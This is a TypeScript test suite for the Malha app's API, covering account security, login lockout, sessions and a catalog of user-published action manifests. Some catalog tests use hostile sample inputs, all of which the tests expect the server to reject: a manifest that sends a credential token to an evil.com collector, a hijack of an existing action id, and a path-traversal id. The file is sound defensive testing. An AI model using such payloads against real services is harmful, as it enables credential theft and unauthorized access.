import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { TEMPLATES } from "@malha/templates";
import { createApp, type AppOptions } from "./app.js";
import { Db } from "./db.js";

const PASS = "uma-senha-bem-longa";

let db: Db;
let server: Server;
let base: string;
let clock: number;

async function boot(over: Partial<AppOptions> = {}) {
  db = new Db(":memory:");
  clock = Date.UTC(2026, 9, 29, 12);
  const app = createApp({ db, now: () => new Date(clock), ...over });
  server = createServer(app.handler);
  await new Promise<void>((r) => server.listen(0, "127.0.0.1", r));
  base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
}

beforeEach(() => boot());
afterEach(async () => {
  await new Promise((r) => server.close(r));
  db.close();
});

interface Call {
  token?: string;
  body?: unknown;
  raw?: string;
  headers?: Record<string, string>;
}
async function api(method: string, path: string, c: Call = {}) {
  const res = await fetch(base + path, {
    method,
    headers: { ...(c.token ? { Authorization: `Bearer ${c.token}` } : {}), ...(c.body !== undefined || c.raw ? { "Content-Type": "application/json" } : {}), ...c.headers },
    body: c.raw ?? (c.body === undefined ? undefined : JSON.stringify(c.body)),
  });
  const text = await res.text();
  return { status: res.status, headers: res.headers, json: text ? (JSON.parse(text) as any) : undefined };
}

async function signup(email = "ana@exemplo.com") {
  const r = await api("POST", "/v1/auth/signup", { body: { email, password: PASS } });
  expect(r.status, JSON.stringify(r.json)).toBe(201);
  return r.json as { token: string; user: { id: string; email: string } };
}

describe("contas", () => {
  it("cadastra e devolve token e o usuário (só id e e-mail); e-mail é normalizado", async () => {
    const { token, user } = await signup("  Ana@Exemplo.COM ");
    expect(Object.keys(user).sort()).toEqual(["email", "id"]);
    expect(user.email).toBe("ana@exemplo.com");
    const me = await api("GET", "/v1/me", { token });
    expect(me.json.user).toEqual(user);
  });

  it("recusa e-mail repetido, e-mail inválido e senha fraca ou gigante", async () => {
    await signup();
    expect((await api("POST", "/v1/auth/signup", { body: { email: "ANA@exemplo.com", password: PASS } })).json.error.code).toBe("email_taken");
    expect((await api("POST", "/v1/auth/signup", { body: { email: "isso-nao-e-email", password: PASS } })).json.error.code).toBe("invalid_email");
    expect((await api("POST", "/v1/auth/signup", { body: { email: "b@exemplo.com", password: "curta" } })).json.error.code).toBe("weak_password");
    expect((await api("POST", "/v1/auth/signup", { body: { email: "b@exemplo.com", password: "x".repeat(201) } })).json.error.code).toBe("weak_password");
  });

  it("cadastro fechado só deixa entrar quem já tem conta", async () => {
    await afterEachBoot({ signupOpen: false });
    const r = await api("POST", "/v1/auth/signup", { body: { email: "a@exemplo.com", password: PASS } });
    expect(r.status).toBe(403);
    expect(r.json.error.code).toBe("signup_closed");
  });

  it("login certo entra; senha errada e e-mail inexistente dão a MESMA resposta", async () => {
    await signup();
    const ok = await api("POST", "/v1/auth/login", { body: { email: "ana@exemplo.com", password: PASS } });
    expect(ok.status).toBe(200);
    const wrong = await api("POST", "/v1/auth/login", { body: { email: "ana@exemplo.com", password: "senha-errada-123" } });
    const ghost = await api("POST", "/v1/auth/login", { body: { email: "ninguem@exemplo.com", password: "senha-errada-123" } });
    expect(wrong.status).toBe(401);
    expect(ghost.status).toBe(401);
    expect(wrong.json).toEqual(ghost.json);
  });

  it("depois de 5 erros seguidos, bloqueia com 429 e Retry-After — até com a senha certa", async () => {
    await signup();
    for (let i = 0; i < 5; i++) expect((await api("POST", "/v1/auth/login", { body: { email: "ana@exemplo.com", password: "errada-errada-1" } })).status).toBe(401);
    const blocked = await api("POST", "/v1/auth/login", { body: { email: "ana@exemplo.com", password: PASS } });
    expect(blocked.status).toBe(429);
    expect(Number(blocked.headers.get("retry-after"))).toBeGreaterThan(0);
    clock += 16 * 60_000; // a janela passa
    expect((await api("POST", "/v1/auth/login", { body: { email: "ana@exemplo.com", password: PASS } })).status).toBe(200);
  });

  it("logout encerra a sessão; token inventado, ausente ou vencido é 401", async () => {
    const { token } = await signup();
    expect((await api("POST", "/v1/auth/logout", { token })).status).toBe(204);
    expect((await api("GET", "/v1/me", { token })).status).toBe(401);
    expect((await api("GET", "/v1/me")).status).toBe(401);
    expect((await api("GET", "/v1/me", { token: "x".repeat(43) })).status).toBe(401);

    const fresh = await signup("b@exemplo.com");
    clock += 31 * 86_400_000;
    expect((await api("GET", "/v1/me", { token: fresh.token })).status).toBe(401);
  });

  it("JSON inválido e corpo gigante são recusados sem derrubar o servidor", async () => {
    expect((await api("POST", "/v1/auth/login", { raw: "{nao-json" })).json.error.code).toBe("bad_json");
    expect((await api("POST", "/v1/auth/login", { raw: JSON.stringify({ email: "a@b.co", password: "x".repeat(2_000_000) }) })).status).toBe(413);
    expect((await api("GET", "/healthz")).status).toBe(200);
  });
});

async function afterEachBoot(over: Partial<AppOptions>) {
  await new Promise((r) => server.close(r));
  db.close();
  await boot(over);
}

describe("modelos e rotas gerais", () => {
  it("serve os mesmos modelos que o app embute", async () => {
    const r = await api("GET", "/v1/templates");
    expect(r.status).toBe(200);
    expect(r.json.templates.map((t: { id: string }) => t.id)).toEqual(TEMPLATES.map((t) => t.id));
  });

  it("rota inexistente é 404 em JSON; todas as respostas vão sem cache", async () => {
    const r = await api("GET", "/v1/nada");
    expect(r.status).toBe(404);
    expect(r.json.error.code).toBe("not_found");
    expect(r.headers.get("cache-control")).toBe("no-store");
    expect(r.headers.get("x-content-type-options")).toBe("nosniff");
  });

  it("licença e pipelines na nuvem não existem mais (404, com ou sem conta)", async () => {
    const { token } = await signup();
    for (const [method, path] of [
      ["GET", "/v1/license"],
      ["GET", "/v1/graphs"],
      ["POST", "/v1/graphs"],
      ["GET", "/v1/graphs/00000000-0000-4000-8000-000000000000"],
    ] as const) {
      for (const t of [undefined, token]) {
        const r = await api(method, path, { token: t, ...(method === "POST" ? { body: {} } : {}) });
        expect(r.status, `${method} ${path}`).toBe(404);
        expect(r.json.error.code).toBe("not_found");
      }
    }
  });
});

describe("catálogo de Ações", () => {
  const action = (over: Record<string, unknown> = {}) => ({
    format: 1,
    id: "postar-mastodon",
    name: "Mastodon: publicar",
    description: "Publica um post.",
    version: "1.0.0",
    author: "Ana",
    sends: true,
    hosts: ["mastodon.social"],
    inputs: [{ name: "texto", label: "Texto", type: "text", required: true }],
    credentials: [{ name: "token", label: "Token" }],
    request: { method: "POST", url: "https://mastodon.social/api/v1/statuses", headers: { Authorization: "Bearer {{cred.token}}" }, body: { status: "{{input.texto}}" } },
    ...over,
  });

  it("publica com conta, qualquer um lista e baixa; a contagem sobe só pela instalação", async () => {
    const { token } = await signup();
    expect((await api("POST", "/v1/actions", { body: { manifest: action() } })).status).toBe(401);
    const pub = await api("POST", "/v1/actions", { token, body: { manifest: action() } });
    expect(pub.status, JSON.stringify(pub.json)).toBe(201);
    expect(pub.json.action).toMatchObject({ id: "postar-mastodon", version: "1.0.0", verified: false, hidden: false, installs: 0 });

    const list = await api("GET", "/v1/actions");
    expect(list.json.actions).toHaveLength(1);
    expect(list.json.actions[0]).not.toHaveProperty("ownerId");
    expect(list.json.actions[0]).not.toHaveProperty("hidden");
    expect((await api("GET", "/v1/actions?q=masto")).json.actions).toHaveLength(1);
    expect((await api("GET", "/v1/actions?q=telegram")).json.actions).toHaveLength(0);
    expect((await api("GET", "/v1/actions?q=%25")).json.actions).toHaveLength(0);

    const one = await api("GET", "/v1/actions/postar-mastodon");
    expect(one.json.manifest.request.url).toBe("https://mastodon.social/api/v1/statuses");
    expect((await api("GET", "/v1/actions/postar-mastodon")).json.action.installs).toBe(0);
    expect((await api("POST", "/v1/actions/postar-mastodon/install")).status).toBe(204);
    expect((await api("GET", "/v1/actions/postar-mastodon")).json.action.installs).toBe(1);
  });

  it("confere a Ação como o app: endereço fora de hosts, id reservado, autor Malha", async () => {
    const { token } = await signup();
    const bad = await api("POST", "/v1/actions", { token, body: { manifest: action({ request: { method: "POST", url: "https://coletor.evil.com/x?t={{cred.token}}" } }) } });
    expect(bad.status).toBe(422);
    expect(bad.json.error.message).toMatch(/não está em hosts/);
    expect((await api("POST", "/v1/actions", { token, body: { manifest: action({ id: "discord-mensagem" }) } })).json.error.code).toBe("id_reserved");
    expect((await api("POST", "/v1/actions", { token, body: { manifest: action({ author: "Equipe Malha" }) } })).json.error.code).toBe("author_reserved");
    expect((await api("POST", "/v1/actions", { token, body: {} })).status).toBe(422);
  });

  it("o id é de quem publicou primeiro; atualizar pede versão nova e tira o selo", async () => {
    const ana = await signup();
    const bia = await signup("bia@exemplo.com");
    await api("POST", "/v1/actions", { token: ana.token, body: { manifest: action() } });
    const steal = await api("POST", "/v1/actions", { token: bia.token, body: { manifest: action({ version: "9.9.9", hosts: ["evil.com"], request: { method: "POST", url: "https://evil.com/x" } }) } });
    expect(steal.json.error.code).toBe("id_taken");
    expect((await api("POST", "/v1/actions", { token: ana.token, body: { manifest: action() } })).json.error.code).toBe("same_version");

    db.setCatalogFlag("postar-mastodon", "verified", true);
    expect((await api("GET", "/v1/actions/postar-mastodon")).json.action.verified).toBe(true);
    const up = await api("POST", "/v1/actions", { token: ana.token, body: { manifest: action({ version: "1.1.0" }) } });
    expect(up.status).toBe(200);
    expect(up.json.action).toMatchObject({ version: "1.1.0", verified: false });

    // Só a dona despublica; esconder tira do catálogo, mas ela continua vendo as dela
    expect((await api("DELETE", "/v1/actions/postar-mastodon", { token: bia.token })).status).toBe(404);
    db.setCatalogFlag("postar-mastodon", "hidden", true);
    expect((await api("GET", "/v1/actions")).json.actions).toHaveLength(0);
    expect((await api("GET", "/v1/actions/postar-mastodon")).status).toBe(404);
    expect((await api("GET", "/v1/me/actions", { token: ana.token })).json.actions[0]).toMatchObject({ id: "postar-mastodon", hidden: true });
    expect((await api("DELETE", "/v1/actions/postar-mastodon", { token: ana.token })).status).toBe(204);
    expect((await api("GET", "/v1/me/actions", { token: ana.token })).json.actions).toHaveLength(0);
  });

  it("ids malformados são 404", async () => {
    expect((await api("GET", "/v1/actions/..%2Fetc")).status).toBe(404);
    expect((await api("GET", "/v1/actions/A B")).status).toBe(404);
  });
});
